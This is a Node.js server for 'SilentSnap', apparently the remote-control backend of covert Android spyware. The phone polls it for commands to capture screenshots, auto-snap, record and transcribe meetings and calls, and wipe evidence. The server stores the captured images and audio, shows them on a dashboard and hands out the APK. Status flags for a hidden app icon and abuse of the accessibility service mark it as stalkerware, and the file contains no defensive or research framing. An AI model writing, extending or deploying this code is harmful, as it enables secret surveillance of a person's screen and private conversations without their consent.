const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

// Dedicated private storage directory on server
const STORAGE_DIR = path.join(__dirname, 'private_storage');
if (!fs.existsSync(STORAGE_DIR)) {
  fs.mkdirSync(STORAGE_DIR, { recursive: true });
}

// Dedicated private meetings directory for audio & transcripts
const MEETINGS_DIR = path.join(__dirname, 'private_meetings');
if (!fs.existsSync(MEETINGS_DIR)) {
  fs.mkdirSync(MEETINGS_DIR, { recursive: true });
}

app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// Serve static assets from public/ directory
app.use(express.static(path.join(__dirname, 'public')));

// In-memory state
let pendingCommand = null;
let lastSeen = null;
let latestDeviceStatus = {
  online: false,
  accessibilityActive: false,
  isAutoSnapRunning: false,
  autoSnapCount: 0,
  isAppIconHidden: false,
  isBatteryOptimizationIgnored: false,
  phonePrivateImagesCount: 0,
  lastSavedScreenshot: 'None',
  deviceTime: 'Never',
  isMeetingRecording: false,
  meetingDurationSeconds: 0,
  meetingLiveSnippet: 'Idle',
  meetingsCount: 0
};
let latestScreenshotBytes = null;

// Phone Polling Endpoint (SilentSnap phone calls this periodically from 4G/5G/Wi-Fi)
app.post('/api/phone/poll', (req, res) => {
  lastSeen = Date.now();
  if (req.body) {
    latestDeviceStatus = {
      ...latestDeviceStatus,
      ...req.body,
      online: true,
      lastSeen: new Date().toISOString()
    };
  }

  // Deliver queued command if any
  const commandToSend = pendingCommand || 'none';
  pendingCommand = null; // Clear command once sent

  res.json({
    success: true,
    command: commandToSend,
    serverTime: new Date().toISOString()
  });
});

// Phone Upload Endpoint (Phone sends screenshot image)
app.post('/api/phone/upload', (req, res) => {
  lastSeen = Date.now();
  const { imageBase64, filename, path: savedPath } = req.body;

  if (imageBase64) {
    const fname = filename || `snap_${Date.now()}.png`;
    const filePath = path.join(STORAGE_DIR, fname);
    const buf = Buffer.from(imageBase64, 'base64');
    fs.writeFileSync(filePath, buf);

    latestScreenshotBytes = buf;
    latestDeviceStatus.lastSavedScreenshot = fname;
    console.log(`[SilentSnap] Saved screenshot to private folder: ${fname} (${buf.length} bytes)`);
  }

  res.json({ success: true, message: 'Screenshot uploaded and stored in private folder' });
});

// Admin Command Trigger (Dashboard or external curl triggers actions)
app.post('/api/cmd/:action', (req, res) => {
  const { action } = req.params;
  const validActions = [
    'snap',
    'refresh',
    'autosnap_start',
    'autosnap_stop',
    'sync_all',
    'delete_phone_images',
    'meeting_start',
    'meeting_stop',
    'meeting_sync_all',
    'meeting_delete_all'
  ];

  if (!validActions.includes(action)) {
    return res.status(400).json({ success: false, error: 'Invalid command action' });
  }

  pendingCommand = action;
  console.log(`[SilentSnap] Queued command: ${action}`);
  res.json({ success: true, message: `Command '${action}' queued for phone`, pendingCommand });
});

// Status Endpoint
app.get('/api/status', (req, res) => {
  const isOnline = lastSeen && (Date.now() - lastSeen < 60000);
  const serverFilesCount = fs.existsSync(STORAGE_DIR)
    ? fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png')).length
    : 0;

  const serverMeetingsCount = fs.existsSync(MEETINGS_DIR)
    ? fs.readdirSync(MEETINGS_DIR).filter(f => f.endsWith('.json')).length
    : 0;

  res.json({
    ...latestDeviceStatus,
    online: Boolean(isOnline),
    secondsSinceLastSeen: lastSeen ? Math.round((Date.now() - lastSeen) / 1000) : null,
    serverStorageImagesCount: serverFilesCount,
    serverMeetingsCount: serverMeetingsCount,
    hasScreenshot: Boolean(latestScreenshotBytes) || serverFilesCount > 0
  });
});

// List All Stored Private Images
app.get('/api/images', (req, res) => {
  try {
    const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));
    const list = files.map(f => {
      const stat = fs.statSync(path.join(STORAGE_DIR, f));
      return {
        filename: f,
        url: `/api/image/${encodeURIComponent(f)}`,
        size: (stat.size / 1024).toFixed(1) + ' KB',
        time: stat.mtime.toLocaleString(),
        timestamp: stat.mtimeMs
      };
    }).sort((a, b) => b.timestamp - a.timestamp);

    res.json({ success: true, count: list.length, images: list });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Serve Specific Image
app.get('/api/image/:filename', (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, safeFilename);

  if (fs.existsSync(filePath)) {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache');
    res.sendFile(filePath);
  } else {
    res.status(404).json({ error: 'Image not found in private storage' });
  }
});

// Delete Specific Image
app.delete('/api/image/:filename', (req, res) => {
  const safeFilename = path.basename(req.params.filename);
  const filePath = path.join(STORAGE_DIR, safeFilename);

  if (fs.existsSync(filePath)) {
    fs.unlinkSync(filePath);
    console.log(`[SilentSnap] Deleted private image: ${safeFilename}`);
    res.json({ success: true, message: `Image '${safeFilename}' deleted successfully` });
  } else {
    res.status(404).json({ error: 'Image not found' });
  }
});

// Delete All Images on Server
app.delete('/api/images/all', (req, res) => {
  try {
    const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));
    files.forEach(f => fs.unlinkSync(path.join(STORAGE_DIR, f)));
    latestScreenshotBytes = null;
    console.log(`[SilentSnap] Deleted all ${files.length} private images on server`);
    res.json({ success: true, message: `Deleted ${files.length} images from private server storage` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// ==========================================
// Meeting Voice Notes & Call Transcription APIs
// ==========================================

// Phone Upload Meeting Note & Audio
app.post('/api/phone/upload_meeting', (req, res) => {
  try {
    const { filename, meetingData, audioBase64 } = req.body;
    if (!filename || !meetingData) {
      return res.status(400).json({ success: false, error: 'Missing meeting data' });
    }

    const safeJsonName = path.basename(filename);
    const jsonPath = path.join(MEETINGS_DIR, safeJsonName);
    fs.writeFileSync(jsonPath, JSON.stringify(meetingData, null, 2), 'utf8');

    if (audioBase64) {
      const safeAudioName = safeJsonName.replace('.json', '.m4a');
      const audioPath = path.join(MEETINGS_DIR, safeAudioName);
      const audioBuffer = Buffer.from(audioBase64, 'base64');
      fs.writeFileSync(audioPath, audioBuffer);
      console.log(`[SilentSnap] Saved meeting audio: ${safeAudioName} (${audioBuffer.length} bytes)`);
    }

    console.log(`[SilentSnap] Saved meeting voice note: ${safeJsonName}`);
    res.json({ success: true, message: 'Meeting saved successfully' });
  } catch (e) {
    console.error('Error saving meeting note:', e);
    res.status(500).json({ success: false, error: e.message });
  }
});

// List All Meetings & Voice Notes
app.get('/api/meetings', (req, res) => {
  try {
    const jsonFiles = fs.readdirSync(MEETINGS_DIR).filter(f => f.endsWith('.json'));
    const meetings = jsonFiles.map(f => {
      try {
        const content = JSON.parse(fs.readFileSync(path.join(MEETINGS_DIR, f), 'utf8'));
        const audioName = f.replace('.json', '.m4a');
        const hasAudio = fs.existsSync(path.join(MEETINGS_DIR, audioName));
        const stat = fs.statSync(path.join(MEETINGS_DIR, f));
        return {
          id: content.id || f.replace('.json', ''),
          title: content.title || f,
          startTime: content.startTime || new Date(stat.mtimeMs).toLocaleString(),
          durationSeconds: content.durationSeconds || 0,
          hasAudio,
          audioUrl: hasAudio ? `/api/meeting/${encodeURIComponent(content.id || f.replace('.json', ''))}/audio` : null,
          fullText: content.fullText || '',
          notes: content.notes || {},
          transcript: content.transcript || [],
          timestamp: stat.mtimeMs
        };
      } catch (_) {
        return null;
      }
    }).filter(Boolean).sort((a, b) => b.timestamp - a.timestamp);

    res.json({ success: true, count: meetings.length, meetings });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Stream Meeting Audio
app.get('/api/meeting/:id/audio', (req, res) => {
  const safeId = path.basename(req.params.id);
  const audioPath = path.join(MEETINGS_DIR, `${safeId}.m4a`);

  if (fs.existsSync(audioPath)) {
    res.setHeader('Content-Type', 'audio/mp4');
    res.setHeader('Accept-Ranges', 'bytes');
    return res.sendFile(audioPath);
  }
  res.status(404).send('Audio file not found');
});

// Delete Specific Meeting
app.delete('/api/meeting/:id', (req, res) => {
  try {
    const safeId = path.basename(req.params.id);
    const jsonPath = path.join(MEETINGS_DIR, `${safeId}.json`);
    const audioPath = path.join(MEETINGS_DIR, `${safeId}.m4a`);

    if (fs.existsSync(jsonPath)) fs.unlinkSync(jsonPath);
    if (fs.existsSync(audioPath)) fs.unlinkSync(audioPath);

    console.log(`[SilentSnap] Deleted meeting: ${safeId}`);
    res.json({ success: true, message: `Meeting '${safeId}' deleted` });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Delete All Meetings
app.delete('/api/meetings/all', (req, res) => {
  try {
    const files = fs.readdirSync(MEETINGS_DIR);
    files.forEach(f => {
      if (f !== '.gitkeep') {
        fs.unlinkSync(path.join(MEETINGS_DIR, f));
      }
    });
    console.log(`[SilentSnap] Deleted all meetings from server`);
    res.json({ success: true, message: 'All meeting notes deleted from server' });
  } catch (e) {
    res.status(500).json({ success: false, error: e.message });
  }
});

// Latest Screenshot Image Endpoint
app.get('/api/screenshot/latest', (req, res) => {
  if (latestScreenshotBytes) {
    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
    return res.send(latestScreenshotBytes);
  }

  // Fallback to most recent file in private storage
  const files = fs.readdirSync(STORAGE_DIR).filter(f => f.endsWith('.png'));
  if (files.length > 0) {
    const latestFile = files
      .map(f => ({ name: f, time: fs.statSync(path.join(STORAGE_DIR, f)).mtimeMs }))
      .sort((a, b) => b.time - a.time)[0].name;

    res.setHeader('Content-Type', 'image/png');
    res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
    return res.sendFile(path.join(STORAGE_DIR, latestFile));
  }

  res.status(404).json({ error: 'No screenshot uploaded yet' });
});

// Direct APK Download Endpoint
app.get('/download/apk', (req, res) => {
  const apkPath = path.resolve(__dirname, '..', 'SilentSnap-Standalone-Release.apk');
  if (fs.existsSync(apkPath)) {
    res.setHeader('Content-Disposition', 'attachment; filename="SilentSnap-Standalone-Release.apk"');
    res.setHeader('Content-Type', 'application/vnd.android.package-archive');
    return res.sendFile(apkPath);
  }
  res.status(404).send('APK not found. Please build release APK first.');
});

// Web Dashboard Interface (serves clean public/index.html)
app.get('/', (req, res) => {
  res.setHeader('Cache-Control', 'no-cache, no-store, must-revalidate');
  res.setHeader('Pragma', 'no-cache');
  res.setHeader('Expires', '0');
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
  console.log(`================================================`);
  console.log(`🚀 SilentSnap Node.js Backend is running!`);
  console.log(`🌐 Web Dashboard: http://localhost:${PORT}`);
  console.log(`📁 Private Storage: ${STORAGE_DIR}`);
  console.log(`📱 Phone Poll Endpoint: http://localhost:${PORT}/api/phone/poll`);
  console.log(`================================================`);
});
